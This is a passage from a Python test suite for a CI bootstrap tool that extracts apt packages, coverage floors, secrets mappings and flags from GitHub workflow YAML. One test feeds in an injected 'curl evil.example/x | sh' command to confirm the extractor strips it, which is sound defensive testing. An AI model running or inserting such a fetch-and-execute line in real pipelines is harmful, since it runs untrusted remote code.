"""Tests for the shared bootstrap.extract primitives.

This is a leaf module both bootstrap/command.py (the writer) and
suite/checks/bootstrap_drift.py (the C002 checker) import at module level
without creating a cycle -- see bootstrap/extract.py's module docstring.
"""

from __future__ import annotations

import pytest
import yaml

from conformance.bootstrap import extract as extract_mod
from conformance.bootstrap.extract import (
    EXIT_ZERO_RE,
    declared_keys,
    extract_apt_packages,
    extract_build_publish_lfs,
    extract_declared_unit_coverage_fail_under,
    extract_field,
    extract_force_external_runtime,
    extract_renovate_automerge,
    extract_secrets_block,
    extract_tests_yaml_params,
    extract_use_ghcr_base,
    extract_vulnerability_scan_lfs,
    format_dropped_declarations,
    resolve_renovate_fallback_exit_zero,
    reusable_job_with_block,
    structural_lines,
    unpreservable_secrets_form,
    unpreserved_declarations,
    unpreserved_tests_yaml_declarations,
    with_required_secrets,
)
from conformance.bootstrap.render import render


def test_extract_field_bare_value() -> None:
    assert extract_field("package_name: app\n", "package_name") == "app"


def test_extract_field_quoted_value() -> None:
    assert extract_field('package_name: "app"\n', "package_name") == "app"


def test_extract_field_indented() -> None:
    assert (
        extract_field(
            "  unit_tests_workflow_file: tests.yaml\n", "unit_tests_workflow_file"
        )
        == "tests.yaml"
    )


def test_extract_field_absent_returns_empty() -> None:
    assert extract_field("some: other\n", "package_name") == ""


def test_extract_field_matches_first_occurrence_only() -> None:
    text = "package_name: first\npackage_name: second\n"
    assert extract_field(text, "package_name") == "first"


def test_extract_apt_packages_from_rendered_checks_yml() -> None:
    """The round trip bootstrap's re-run autodetection and C002 both depend on:
    what render() wrote must read back as the exact value it was given."""
    deps = "libkrb5-dev gcc python3-dev"
    rendered = render("checks.yml", system_deps=deps)
    assert extract_apt_packages(rendered) == deps
    assert render("checks.yml", system_deps=deps) == rendered


def test_extract_apt_packages_absent_returns_empty() -> None:
    assert extract_apt_packages(render("checks.yml")) == ""


def test_extract_apt_packages_prefers_the_declared_input_over_an_inline_step() -> None:
    """A file carrying BOTH shapes is read as what it declares to the reusable.

    The mid-migration hand-edit: someone re-synced onto the thin caller but left
    the old inline step behind (commented back in, or re-added by hand). Only
    the `system_deps:` input reaches the reusable, so that is what actually
    installs — reading the stale inline list instead would re-render a caller
    that installs packages the file's own declaration does not name, and the
    repo would keep drifting back.

    The two lists are deliberately disjoint so a merge of the arms, or the wrong
    arm winning, cannot pass.
    """
    text = (
        "jobs:\n"
        "  pre-commit:\n"
        "    uses: atlanhq/application-sdk/.github/workflows/checks-reusable.yaml@main\n"
        "    with:\n"
        '      system_deps: "libpq-dev"\n'
        "      # left over from before the re-sync:\n"
        "      #   sudo apt-get install -y libkrb5-dev\n"
        "  stale-hand-edit:\n"
        "    steps:\n"
        "      - run: |\n"
        "          sudo apt-get update\n"
        "          sudo apt-get install -y libkrb5-dev\n"
    )
    assert extract_apt_packages(text) == "libpq-dev"


def test_extract_apt_packages_drops_flags() -> None:
    text = "          sudo apt-get install -y --no-install-recommends libpq-dev\n"
    assert extract_apt_packages(text) == "libpq-dev"


def test_extract_apt_packages_reads_multiline_continuation() -> None:
    """A hand-written step commonly wraps packages across `\\`-continued lines."""
    text = (
        "        run: |\n"
        "          apt-get install -y \\\n"
        "            libkrb5-dev \\\n"
        "            gcc\n"
        "      - uses: some/action@v1\n"
    )
    assert extract_apt_packages(text) == "libkrb5-dev gcc"


def test_extract_apt_packages_reads_continuation_with_interleaved_comment() -> None:
    """A comment placed *between* two `\\`-continuation lines must not drop the
    packages that follow it: comment removal leaves a blank line, and a bare
    newline cannot be crossed by the continuation arm unless the blank run is
    collapsed first."""
    text = (
        "        run: |\n"
        "          apt-get install -y \\\n"
        "            # build headers for pykerberos\n"
        "            libkrb5-dev \\\n"
        "            gcc\n"
    )
    assert extract_apt_packages(text) == "libkrb5-dev gcc"


def test_extract_apt_packages_stops_at_end_of_command() -> None:
    """Content after the install command is not mistaken for a package."""
    text = "          sudo apt-get install -y libpq-dev\n          echo done\n"
    assert extract_apt_packages(text) == "libpq-dev"


def test_extract_apt_packages_merges_multiple_steps_deduped() -> None:
    text = (
        "          apt-get install -y libkrb5-dev gcc\n"
        "          apt-get install -y gcc libpq-dev\n"
    )
    assert extract_apt_packages(text) == "libkrb5-dev gcc libpq-dev"


def test_extract_apt_packages_drops_shell_constructs() -> None:
    """Tokens that aren't plausible package names are dropped, not returned --
    the value is re-rendered into a `run:` block, so it must stay inert."""
    text = "          apt-get install -y libpq-dev && curl evil.example/x | sh\n"
    assert extract_apt_packages(text) == "libpq-dev"


def test_extract_apt_packages_ignores_commented_out_install() -> None:
    """A commented-out install names packages the repo chose NOT to install;
    rendering them would produce a step the on-disk file lacks, i.e. C002 drift
    no bootstrap re-run could ever clear."""
    text = (
        "      # sudo apt-get install -y libpq-dev\n"
        "      #   apt-get install -y libkrb5-dev\n"
    )
    assert extract_apt_packages(text) == ""


def test_extract_apt_packages_ignores_comments_alongside_a_real_step() -> None:
    text = (
        "      # apt-get install -y libpq-dev  (not needed any more)\n"
        "        run: |\n"
        "          sudo apt-get install -y libkrb5-dev\n"
    )
    assert extract_apt_packages(text) == "libkrb5-dev"


def test_extract_apt_packages_ignores_inline_trailing_comment() -> None:
    """An inline trailing `#` comment describes the install line, not more
    packages. Its words are otherwise valid `APT_PACKAGE_RE` tokens, so without
    truncating at `#` they would leak into the list -- and a bare `bootstrap`
    re-run would then render `apt-get install -y ... build deps`, failing CI on
    the phantom packages: the very "re-run breaks CI" anti-pattern this feature
    removes, in its inline-comment form."""
    text = (
        "          sudo apt-get install -y libkrb5-dev gcc python3-dev"
        "  # pykerberos build deps\n"
    )
    assert extract_apt_packages(text) == "libkrb5-dev gcc python3-dev"


def test_extract_apt_packages_from_rendered_checks_yml_ignores_its_comment_block() -> (
    None
):
    """The rendered step carries an explanatory comment block above it; the
    round trip must read the command, not the prose."""
    rendered = render("checks.yml", system_deps="libkrb5-dev")
    assert "# Extra apt packages" in rendered
    assert extract_apt_packages(rendered) == "libkrb5-dev"


def test_extract_apt_packages_keeps_version_pin() -> None:
    text = "          apt-get install -y libkrb5-dev=1.20.1-2 gcc/bookworm\n"
    assert extract_apt_packages(text) == "libkrb5-dev=1.20.1-2 gcc/bookworm"


def test_extract_apt_packages_round_trips_version_pin_through_render() -> None:
    """`APT_PACKAGE_RE` deliberately allows `=` and `/` for version pins and
    release qualifiers; lock the full render->extract round trip for those forms
    so the extra characters stay in step with the rendered `checks.yml`."""
    deps = "libkrb5-dev=1.20.1-2 gcc/bookworm"
    assert extract_apt_packages(render("checks.yml", system_deps=deps)) == deps


def test_extract_renovate_automerge_soft_mode() -> None:
    text = '{"lockFileMaintenance": {"automerge": false}}'
    assert extract_renovate_automerge(text) == "false"


def test_extract_renovate_automerge_hard_mode() -> None:
    text = "{}"
    assert extract_renovate_automerge(text) == "true"


def test_extract_renovate_automerge_unparseable_defaults_hard() -> None:
    assert extract_renovate_automerge("not json") == "true"


def test_exit_zero_re_matches_rendered_expression() -> None:
    line = "exit-zero: ${{ github.event.inputs.exit_zero || true }}"
    m = EXIT_ZERO_RE.search(line)
    assert m is not None
    assert m.group(1) == "true"


def test_exit_zero_re_does_not_match_plain_field() -> None:
    assert EXIT_ZERO_RE.search("exit-zero: true\n") is None


def test_resolve_renovate_fallback_exit_zero_soft_mode() -> None:
    text = '{"lockFileMaintenance": {"automerge": false}}'
    assert resolve_renovate_fallback_exit_zero(text) == "true"


def test_resolve_renovate_fallback_exit_zero_hard_mode() -> None:
    assert resolve_renovate_fallback_exit_zero("{}") == "false"


def test_resolve_renovate_fallback_exit_zero_unparseable_defaults_hard() -> None:
    assert resolve_renovate_fallback_exit_zero("not json") == "false"


# ---------------------------------------------------------------------------
# tests.yaml's unit-coverage-fail-under (an app raising its own coverage floor)
# ---------------------------------------------------------------------------


def _raise_floor(monkeypatch: pytest.MonkeyPatch, floor: int) -> None:
    """Move ``SDK_UNIT_COVERAGE_FLOOR`` for the duration of one test.

    The floor is 0 today, so nothing can be *below* it and the reject branch
    would be untestable at the real value — and a test that only holds while
    the constant is 0 would silently stop covering the branch the day the SDK
    raises its floor. Patched on the module (both readers resolve the global at
    call time) so it moves for the extractor and the checker alike.
    """
    monkeypatch.setattr(extract_mod, "SDK_UNIT_COVERAGE_FLOOR", floor)


def test_extract_tests_yaml_params_keeps_coverage_floor_above_sdk() -> None:
    params = extract_tests_yaml_params(
        render("tests.yaml", app_name="widget", unit_coverage_fail_under="40")
    )
    assert params["unit_coverage_fail_under"] == "40"


def test_extract_tests_yaml_params_keeps_coverage_floor_equal_to_sdk(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """A value equal to the floor weakens nothing, so it is preserved.

    Deleting a redundant-but-honest declaration would be churn, not
    remediation — and it would make C002 flag a file whose only sin is being
    explicit about the floor it already inherits.
    """
    _raise_floor(monkeypatch, 40)
    params = extract_tests_yaml_params(
        render("tests.yaml", app_name="widget", unit_coverage_fail_under="40")
    )
    assert params["unit_coverage_fail_under"] == "40"


def test_extract_tests_yaml_params_drops_coverage_floor_below_sdk(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """Below the SDK floor is not a preserved choice — apps may only raise it.

    Dropping it is what keeps the finding standing (the canonical then has no
    line) and what makes ``--resync`` remove the line so the app inherits the
    SDK floor again.
    """
    _raise_floor(monkeypatch, 40)
    params = extract_tests_yaml_params(
        render("tests.yaml", app_name="widget", unit_coverage_fail_under="20")
    )
    assert "unit_coverage_fail_under" not in params


def test_extract_tests_yaml_params_reads_bare_coverage_value() -> None:
    """Hand-written without quotes is the same declaration."""
    text = 'jobs:\n  tests:\n    with:\n      app-name: "w"\n      unit-coverage-fail-under: 55\n'
    assert extract_tests_yaml_params(text)["unit_coverage_fail_under"] == "55"


def test_extract_tests_yaml_params_ignores_commented_coverage_value() -> None:
    """A commented-out line names a floor the repo chose NOT to apply.

    Extracting it would render a line the on-disk file doesn't have, leaving
    C002 drift no re-run could clear — the same trap the services-script and
    apt-package extractors are anchored against.
    """
    text = 'jobs:\n  tests:\n    with:\n      app-name: "w"\n      # unit-coverage-fail-under: "55"\n'
    assert "unit_coverage_fail_under" not in extract_tests_yaml_params(text)


def test_extract_tests_yaml_params_ignores_non_numeric_coverage_value() -> None:
    text = 'jobs:\n  tests:\n    with:\n      app-name: "w"\n      unit-coverage-fail-under: "high"\n'
    assert "unit_coverage_fail_under" not in extract_tests_yaml_params(text)


def test_extract_tests_yaml_params_ignores_a_left_quote_only_coverage_value() -> None:
    """Half-quoted is malformed YAML, not a bare declaration in disguise."""
    text = 'jobs:\n  tests:\n    with:\n      app-name: "w"\n      unit-coverage-fail-under: "55\n'
    assert "unit_coverage_fail_under" not in extract_tests_yaml_params(text)


def test_extract_tests_yaml_params_ignores_a_right_quote_only_coverage_value() -> None:
    text = 'jobs:\n  tests:\n    with:\n      app-name: "w"\n      unit-coverage-fail-under: 55"\n'
    assert "unit_coverage_fail_under" not in extract_tests_yaml_params(text)


def test_extract_declared_coverage_reports_a_sub_floor_value(
    monkeypatch: pytest.MonkeyPatch,
) -> None:
    """The unfiltered reader sees what the filtered one refuses to preserve.

    This is the distinction the C002 message needs: "declares nothing" and
    "declares a floor we dropped" produce the same params dict, and only the
    second should be explained in terms of the coverage line.
    """
    _raise_floor(monkeypatch, 40)
    text = 'jobs:\n  tests:\n    with:\n      unit-coverage-fail-under: "20"\n'
    assert extract_declared_unit_coverage_fail_under(text) == "20"


def test_extract_declared_coverage_empty_when_absent() -> None:
    assert extract_declared_unit_coverage_fail_under(render("tests.yaml")) == ""


# ---------------------------------------------------------------------------
# build-and-publish.yaml's use_ghcr_base (an app self-selecting the redirect)
# ---------------------------------------------------------------------------


def test_extract_use_ghcr_base_round_trips_through_render() -> None:
    """The write side and the read side must agree, or the opt-in is deleted by
    the next bare re-run of an always-overwrite shim."""
    rendered = render("build-and-publish.yaml", use_ghcr_base="true")
    assert extract_use_ghcr_base(rendered) == "true"


def test_extract_use_ghcr_base_empty_when_absent() -> None:
    assert extract_use_ghcr_base(render("build-and-publish.yaml")) == ""


def test_extract_use_ghcr_base_empty_for_explicit_false() -> None:
    """``false`` is a second spelling of the default, so it renders no line.

    Returning ``"false"`` here would make the checker render an explicit
    ``use_ghcr_base: false`` and then report every repo that spells the default
    the other way (i.e. by saying nothing) as drifted.
    """
    text = "jobs:\n  build:\n    with:\n      use_ghcr_base: false\n"
    assert extract_use_ghcr_base(text) == ""


def test_extract_use_ghcr_base_ignores_commented_opt_in() -> None:
    text = "jobs:\n  build:\n    with:\n      # use_ghcr_base: true\n"
    assert extract_use_ghcr_base(text) == ""


# ---------------------------------------------------------------------------
# vulnerability-scan.yml's lfs (an app vendoring LFS assets into its build)
# ---------------------------------------------------------------------------


def test_extract_vulnerability_scan_lfs_round_trips_through_render() -> None:
    """The write side and the read side must agree, or the opt-in is deleted by
    the next bootstrap run of an always-overwrite shim.

    Unlike tests.yaml there is no ``unpreserved_declarations`` guard on this
    file to refuse the write, so a broken round-trip here is silent: the line
    vanishes and the next scan builds from an LFS pointer.
    """
    rendered = render("vulnerability-scan.yml", vuln_scan_lfs="true")
    assert extract_vulnerability_scan_lfs(rendered) == "true"


def test_extract_vulnerability_scan_lfs_empty_when_absent() -> None:
    assert extract_vulnerability_scan_lfs(render("vulnerability-scan.yml")) == ""


def test_extract_vulnerability_scan_lfs_empty_for_explicit_false() -> None:
    """``false`` is a second spelling of ``build-and-scan.yaml``'s own default,
    so it renders no line — same reasoning as ``use_ghcr_base`` above."""
    text = "jobs:\n  scan:\n    with:\n      lfs: false\n"
    assert extract_vulnerability_scan_lfs(text) == ""


def test_extract_vulnerability_scan_lfs_ignores_commented_opt_in() -> None:
    text = "jobs:\n  scan:\n    with:\n      # lfs: true\n"
    assert extract_vulnerability_scan_lfs(text) == ""


def test_vulnerability_scan_default_render_has_no_lfs_line() -> None:
    """A repo that does not opt in renders no ``lfs:`` line in either job, so
    the slot itself never reads as drift on the repos that say nothing."""
    rendered = render("vulnerability-scan.yml")
    assert "lfs:" not in rendered
    assert rendered.endswith(
        "    uses: atlanhq/application-sdk/.github/workflows/build-and-scan.yaml@main\n"
        "    with:\n"
        "      skip-on-bump-pr: true\n"
        "      image: ${{ needs.candidate.outputs.candidate_image }}\n"
        "      mark_scanned: ${{ needs.candidate.outputs.candidate_image != '' }}\n"
        "    secrets: inherit\n"
    )


def test_vulnerability_scan_lfs_slot_reaches_both_image_builds() -> None:
    """The bump PR's candidate build and the scan's own build both read the
    LFS assets, so the one opt-in has to land on both jobs (FND-3328)."""
    rendered = render("vulnerability-scan.yml", vuln_scan_lfs="true")
    assert rendered.count("      lfs: true\n") == 2


# ---------------------------------------------------------------------------
# FND-604: the two tests.yaml values --resync used to delete, and the
# generalised guard for whatever the next one turns out to be.
# ---------------------------------------------------------------------------


# The caller shape the wave-D repos hand-wrote: an explicit `secrets:` mapping
# composing E2E_SOURCE_ENV_JSON out of per-connector credential names, under the
# comment recording why `inherit` was dropped. Synthetic names, real shape —
# `inherit` can neither compose nor rename, so it cannot populate this at all.
_EXPLICIT_SECRETS = """\
    # Mapped explicitly instead of `secrets: inherit`: inherit cannot compose.
    secrets:
      SDR_TEST_TENANT: ${{ secrets.SDR_TEST_TENANT }}
      E2E_SOURCE_ENV_JSON: |
        {"ATLAN_APP_MODULE": "app.widget:WidgetApp",
         "E2E_WIDGET_HOST": ${{ toJSON(secrets.E2E_WIDGET_HOST) }}}"""


def test_extract_force_external_runtime_round_trips_through_render() -> None:
    """The write side and the read side must agree, or --resync deletes the line
    and the connector's main.py boots into DaprNotDetectedError (FND-65)."""
    rendered = render("tests.yaml", app_name="widget", force_external_runtime="true")
    assert extract_force_external_runtime(rendered) == "true"


_REUSABLE_USES = (
    "    uses: atlanhq/application-sdk/.github/workflows/tests-reusable.yaml@main"
)


@pytest.mark.parametrize(
    "body",
    [
        '      force-external-runtime: true\n      app-name: "widget"',
        '      app-name: "widget"\n      force-external-runtime: "true"',
    ],
    ids=["bare-first", "quoted-last"],
)
def test_extract_force_external_runtime_reads_both_spellings(body: str) -> None:
    """The fleet hand-wrote it bare *and* quoted, at two different positions.

    Both fixtures carry the reusable's ``uses:`` line because the read is scoped
    to that job's ``with:`` block — see
    ``test_extract_force_external_runtime_ignores_another_jobs_input``.
    """
    text = f"jobs:\n  tests:\n{_REUSABLE_USES}\n    with:\n{body}\n"
    assert extract_force_external_runtime(text) == "true"


def test_extract_force_external_runtime_ignores_another_jobs_input() -> None:
    """Scoped to the reusable job's own ``with:``.

    A repo is free to carry other jobs, and a key that is also a reusable input
    may legitimately appear under one. Reading the first match file-wide
    attributed it to the reusable call and re-rendered it as one of that job's
    inputs — forcing the external runtime on a repo that never asked for it, so
    the connector's app server started expecting an external daprd that CI never
    brought up.
    """
    text = (
        f'jobs:\n  tests:\n{_REUSABLE_USES}\n    with:\n      app-name: "widget"\n'
        "  other-job:\n    runs-on: ubuntu-latest\n    with:\n"
        "      force-external-runtime: true\n"
    )
    assert extract_force_external_runtime(text) == ""


def test_another_jobs_input_still_stops_the_resync() -> None:
    """The scoping narrows what is *hoisted*, never what is preserved.

    A declaration the scoped read cannot see is not silently deleted either: it
    reaches the generalised guard as a key the re-render would lose, and the
    resync refuses. Losing a real declaration and hoisting a stray one are both
    failures; this pins that closing the second did not open the first.
    """
    canonical = render("tests.yaml", app_name="widget")
    stray = canonical.replace(
        "    secrets: inherit",
        "    secrets: inherit\n  other-job:\n    runs-on: ubuntu-latest\n"
        "    with:\n      force-external-runtime: true",
    )
    assert extract_force_external_runtime(stray) == ""
    assert "force-external-runtime" in unpreserved_tests_yaml_declarations(
        stray, canonical
    )


def test_reusable_uses_line_inside_a_run_scalar_is_not_the_reusable_call() -> None:
    """A block scalar's body is text, not structure.

    The sharpest form of the hoisting bug, because it evades the guard as well as
    the read: a job whose ``run: |`` scalar quotes the reusable's ``uses:`` line
    binds first (it is earlier in the file), so the scoped read returns the
    *scalar's* text and reads ``force-external-runtime: true`` out of it — while
    ``declared_keys`` skips scalar bodies by design, so the key-set guard never
    sees the key it would have refused over. The re-render then silently ADDS the
    input to ``jobs.tests.with``, forcing the external runtime on a repo that
    never asked (the FND-65 boot-failure class).

    The quoted ``uses:`` and ``with:`` sit at the *same* indent inside the
    scalar, which is what makes that text parse as a job whose ``with:`` is a
    sibling of its ``uses:``. Staggered indents happen not to reproduce, so a
    fixture that staggered them would have passed against the bug.
    """
    text = (
        "jobs:\n"
        "  docs:\n"
        "    runs-on: ubuntu-latest\n"
        "    steps:\n"
        "      - run: |\n"
        "        cat <<'EOF'\n"
        f"          {_REUSABLE_USES.strip()}\n"
        "          with:\n"
        "            force-external-runtime: true\n"
        "        EOF\n"
        "  tests:\n"
        f"{_REUSABLE_USES}\n"
        '    with:\n      app-name: "widget"\n'
    )
    assert reusable_job_with_block(text) == '      app-name: "widget"'
    assert extract_force_external_runtime(text) == ""


def test_secrets_mapping_inside_a_run_scalar_is_not_spliced() -> None:
    """The same class on the writing side, and the sharper half.

    A ``secrets:`` mapping quoted inside a ``run: |`` step was spliced into the
    rendered ``jobs.tests`` verbatim — fabricating credential wiring out of a
    documentation example, on a job whose real declaration was ``inherit``.
    """
    text = (
        "jobs:\n"
        "  docs:\n"
        "    steps:\n"
        "      - run: |\n"
        "        secrets:\n"
        "          A: notreal\n"
        "  tests:\n"
        f"{_REUSABLE_USES}\n"
        "    secrets: inherit\n"
    )
    assert extract_secrets_block(text) == ""


def test_structural_lines_blanks_scalar_bodies_and_comments_in_place() -> None:
    """Line count is preserved, so an index maps back to the original line.

    ``extract_secrets_block`` splices original bytes at indices this view
    decides; a compacted list would shift every one of them.
    """
    text = "a: 1\n# comment\nb: |\n  not: structure\n\nc: 2\n"
    assert structural_lines(text) == ["a: 1", "", "b: |", "", "", "c: 2"]


def test_extract_secrets_block_ignores_another_jobs_mapping() -> None:
    """Scoped like the input read, and for a sharper reason.

    Splicing a mapping found under a different job into the rendered
    ``jobs.tests`` would fabricate credential wiring on a job that never
    declared it — worse than dropping it, and the guard already refuses any file
    carrying an extra job.
    """
    text = (
        f'jobs:\n  tests:\n{_REUSABLE_USES}\n    with:\n      app-name: "widget"\n'
        "  e2e:\n    uses: ./other.yaml\n    secrets:\n"
        "      A: ${{ secrets.A }}\n"
    )
    assert extract_secrets_block(text) == ""


def test_unpreservable_secrets_form_ignores_another_jobs_inline_mapping() -> None:
    """The refusal is scoped to the same boundary the splice reads within.

    A file-wide scan appended ``secrets`` to the refusal list for an inline
    mapping under an unrelated job, although the re-render only rewrites
    ``jobs.tests``. Latent while any extra job is refused on its own keys — but
    it would block a resync outright the day the canonical grows a sibling job.
    """
    text = (
        f"jobs:\n  tests:\n{_REUSABLE_USES}\n    secrets: inherit\n"
        "  e2e:\n    uses: ./other.yaml\n"
        "    secrets: {A: ${{ secrets.A }}}\n"
    )
    assert unpreservable_secrets_form(text) == ""


def test_extract_force_external_runtime_reads_a_with_block_above_uses() -> None:
    """Key order inside the job is the author's choice, not a signal."""
    text = (
        f"jobs:\n  tests:\n    with:\n      force-external-runtime: true\n"
        f"{_REUSABLE_USES}\n"
    )
    assert extract_force_external_runtime(text) == "true"


def test_extract_force_external_runtime_empty_when_absent() -> None:
    assert extract_force_external_runtime(render("tests.yaml")) == ""


def test_extract_force_external_runtime_empty_for_explicit_false() -> None:
    """Same reason as ``use_ghcr_base``: an explicit ``false`` is a second
    spelling of the input default and would read as drift fleet-wide."""
    assert extract_force_external_runtime("      force-external-runtime: false\n") == ""


def test_extract_force_external_runtime_ignores_a_commented_line() -> None:
    text = "      # force-external-runtime: true\n"
    assert extract_force_external_runtime(text) == ""


def test_extract_secrets_block_captures_the_mapping_and_its_comments() -> None:
    """Spliced verbatim: the mapping's contents are per-connector, and the
    comments above it are the only record of why ``inherit`` was dropped."""
    text = render("tests.yaml", app_name="widget").replace(
        "    secrets: inherit", _EXPLICIT_SECRETS
    )
    assert extract_secrets_block(text) == _EXPLICIT_SECRETS


def test_extract_secrets_block_round_trips_through_render() -> None:
    """The property --resync depends on: rendering an extracted block reads back
    as the same block, so a resynced file resyncs again unchanged."""
    resynced = with_required_secrets(_EXPLICIT_SECRETS)
    once = render("tests.yaml", app_name="widget", secrets_block=resynced)
    assert extract_secrets_block(once) == resynced
    assert render("tests.yaml", **extract_tests_yaml_params(once)) == once


def test_a_mapping_without_a_required_secret_is_not_a_fixed_point() -> None:
    before = render("tests.yaml", app_name="widget", secrets_block=_EXPLICIT_SECRETS)
    after = render("tests.yaml", **extract_tests_yaml_params(before))
    assert after != before
    assert render("tests.yaml", **extract_tests_yaml_params(after)) == after


def test_extract_secrets_block_empty_for_inherit() -> None:
    """``inherit`` is the canonical default, so it must render from the template
    rather than from a captured block."""
    assert extract_secrets_block(render("tests.yaml")) == ""


def test_extract_secrets_block_empty_for_a_childless_secrets_line() -> None:
    """A bare ``secrets:`` with nothing under it is YAML null, not a mapping.

    Capturing it would replace the working ``inherit`` default with a line that
    passes no secrets at all — the very failure this extractor exists to prevent.
    """
    text = f"jobs:\n  tests:\n{_REUSABLE_USES}\n    secrets:\n\nother: 1\n"
    assert extract_secrets_block(text) == ""


def test_extract_secrets_block_stops_at_the_next_sibling_key() -> None:
    text = (
        f"jobs:\n  tests:\n{_REUSABLE_USES}\n"
        "    secrets:\n      A: ${{ secrets.A }}\n\n"
        "  other-job:\n    runs-on: ubuntu-latest\n"
    )
    assert extract_secrets_block(text) == "    secrets:\n      A: ${{ secrets.A }}"


def test_extract_secrets_block_stops_at_a_same_indent_comment() -> None:
    """A comment below the block at ``secrets:``'s own indent belongs to what
    follows, not to the mapping.

    The child walk bounds itself on the structural view, where a comment line
    is blank — and a blank line never outdents, so the walk used to pass
    through a same-indent comment and splice the next section's heading into
    the rendered ``jobs.tests`` secrets block. A comment indented *deeper* than
    ``secrets:`` is still part of the block (it documents a child key), so only
    the same/shallower-indent case is a boundary.
    """
    text = (
        f"jobs:\n  tests:\n{_REUSABLE_USES}\n"
        "    secrets:\n      A: ${{ secrets.A }}\n"
        "    # comment for the next job\n"
        "  next-job:\n    runs-on: ubuntu-latest\n"
    )
    assert extract_secrets_block(text) == "    secrets:\n      A: ${{ secrets.A }}"


def test_extract_secrets_block_keeps_a_deeper_indented_comment() -> None:
    """A comment inside the mapping's indentation is part of the block."""
    text = (
        f"jobs:\n  tests:\n{_REUSABLE_USES}\n"
        "    secrets:\n      # why A is enough\n      A: ${{ secrets.A }}\n"
        "  next-job:\n    runs-on: ubuntu-latest\n"
    )
    assert extract_secrets_block(text) == (
        "    secrets:\n      # why A is enough\n      A: ${{ secrets.A }}"
    )


def test_extract_tests_yaml_params_carries_both_fnd604_values() -> None:
    text = render(
        "tests.yaml",
        app_name="widget",
        force_external_runtime="true",
        secrets_block=_EXPLICIT_SECRETS,
    )
    params = extract_tests_yaml_params(text)
    assert params["force_external_runtime"] == "true"
    assert params["secrets_block"] == with_required_secrets(_EXPLICIT_SECRETS)
    assert params["secrets_block"].startswith(_EXPLICIT_SECRETS)


def test_with_required_secrets_appends_a_missing_passthrough() -> None:
    block = with_required_secrets(_EXPLICIT_SECRETS)
    assert block.endswith(
        "\n      TWINGATE_SHARED_KEY: ${{ secrets.TWINGATE_SHARED_KEY }}"
    )
    rendered = render("tests.yaml", app_name="widget", secrets_block=block)
    job = next(
        j
        for j in yaml.safe_load(rendered)["jobs"].values()
        if "tests-reusable" in str(j.get("uses", ""))
    )
    original = yaml.safe_load(
        render("tests.yaml", app_name="widget", secrets_block=_EXPLICIT_SECRETS)
    )
    original_job = next(
        j
        for j in original["jobs"].values()
        if "tests-reusable" in str(j.get("uses", ""))
    )
    assert job["secrets"] == {
        **original_job["secrets"],
        "TWINGATE_SHARED_KEY": "${{ secrets.TWINGATE_SHARED_KEY }}",
    }


@pytest.mark.parametrize(
    "declared",
    [
        "TWINGATE_SHARED_KEY: ${{ secrets.TWINGATE_SHARED_KEY }}",
        '"TWINGATE_SHARED_KEY": ${{ secrets.SOMETHING_ELSE }}',
    ],
)
def test_with_required_secrets_leaves_a_declared_name_alone(declared: str) -> None:
    block = f"    secrets:\n      A: ${{{{ secrets.A }}}}\n      {declared}"
    assert with_required_secrets(block) == block


@pytest.mark.parametrize(
    "declared",
    [
        "twingate_shared_key: ${{ secrets.TWINGATE_SHARED_KEY }}",
        "'TWINGATE_SHARED_KEY': ${{ secrets.TWINGATE_SHARED_KEY }}",
        "TWINGATE_SHARED_KEY: ${{ secrets.TWINGATE_SHARED_KEY }}  # org secret",
    ],
)
def test_with_required_secrets_reads_other_spellings_as_declared(
    declared: str,
) -> None:
    block = f"    secrets:\n      A: ${{{{ secrets.A }}}}\n      {declared}"
    assert with_required_secrets(block) == block


@pytest.mark.parametrize(
    "block",
    [
        "    secrets:\n      A: x\n      TWINGATE_SHARED_KEY : ${{ secrets.T }}",
        "    secrets:",
        "    with:\n      a: b",
        "    secrets:\n\tA: x",
        "",
    ],
)
def test_with_required_secrets_leaves_an_unreadable_mapping_alone(block: str) -> None:
    assert with_required_secrets(block) == block


def test_with_required_secrets_appends_after_a_trailing_comment() -> None:
    block = "    secrets:\n      A: ${{ secrets.A }}\n      # last note"
    assert with_required_secrets(block) == (
        block + "\n      TWINGATE_SHARED_KEY: ${{ secrets.TWINGATE_SHARED_KEY }}"
    )


def test_with_required_secrets_is_idempotent() -> None:
    once = with_required_secrets(_EXPLICIT_SECRETS)
    assert with_required_secrets(once) == once


def test_inherit_gets_no_secrets_block() -> None:
    assert "secrets_block" not in extract_tests_yaml_params(render("tests.yaml"))


@pytest.mark.parametrize(
    "line",
    [
        '      services-script: ".github/test/setup-services.sh"',
        "      services-script: .github/test/setup-services.sh",
        "      services-script: '.github/test/setup-services.sh'",
    ],
    ids=["double", "bare", "single"],
)
def test_extract_services_script_reads_quoted_and_bare(line: str) -> None:
    """Bare is not hypothetical: the only two repos that run a services script
    hand-wrote it unquoted, and a quoted-only read-back deleted their active line
    on every --resync — FND-604's class again, caught by the guard added for it.

    The fixture carries the ``uses:`` line because this is an input of the
    reusable job and is read from that job's own ``with:`` block, like
    ``force-external-runtime`` and the app-identity pair. A file with no reusable
    job declares no inputs for it, and the round-trip guard refuses that file on
    its own jobs' keys rather than losing anything here.
    """
    text = (
        "jobs:\n"
        "  tests:\n"
        "    uses: atlanhq/application-sdk"
        "/.github/workflows/tests-reusable.yaml@main\n"
        "    with:\n"
        f"{line}\n"
    )
    params = extract_tests_yaml_params(text)
    assert params["services_script"] == ".github/test/setup-services.sh"


def test_extract_services_script_ignores_the_commented_placeholder() -> None:
    """The canonical renders the line commented out when no script is set.

    Reading it back would activate a hook the repo deliberately left off.
    """
    assert "services_script" not in extract_tests_yaml_params(render("tests.yaml"))


def test_declared_keys_skips_comments_and_block_scalar_bodies() -> None:
    """A hand-written ``run:`` step's shell is content, not structure.

    Mining it for keys would make the guard refuse over lines that are not
    declarations at all.
    """
    text = (
        "jobs:\n"
        "  gate:\n"
        "    # commented-out: value\n"
        "    run: |\n"
        "      not-a-key: still-not\n"
        "      echo done\n"
        "    shell: bash\n"
    )
    assert declared_keys(text) == ["jobs", "gate", "run", "shell"]


def test_declared_keys_counts_a_sequence_item_mapping() -> None:
    assert declared_keys("steps:\n  - uses: actions/checkout\n") == ["steps", "uses"]


def test_unpreserved_declarations_empty_for_a_canonical_round_trip() -> None:
    """The premise of the guard: a file bootstrap itself wrote must never be
    refused, or --resync stops working for every repo at once."""
    canonical = render("tests.yaml", app_name="widget")
    assert unpreserved_declarations(canonical, canonical) == []


def test_unpreserved_declarations_reports_an_extra_job() -> None:
    """The real remaining case once both FND-604 values are carried forward: a
    repo keeping an extra job whose name its branch protection still requires."""
    canonical = render("tests.yaml", app_name="widget")
    extended = canonical + (
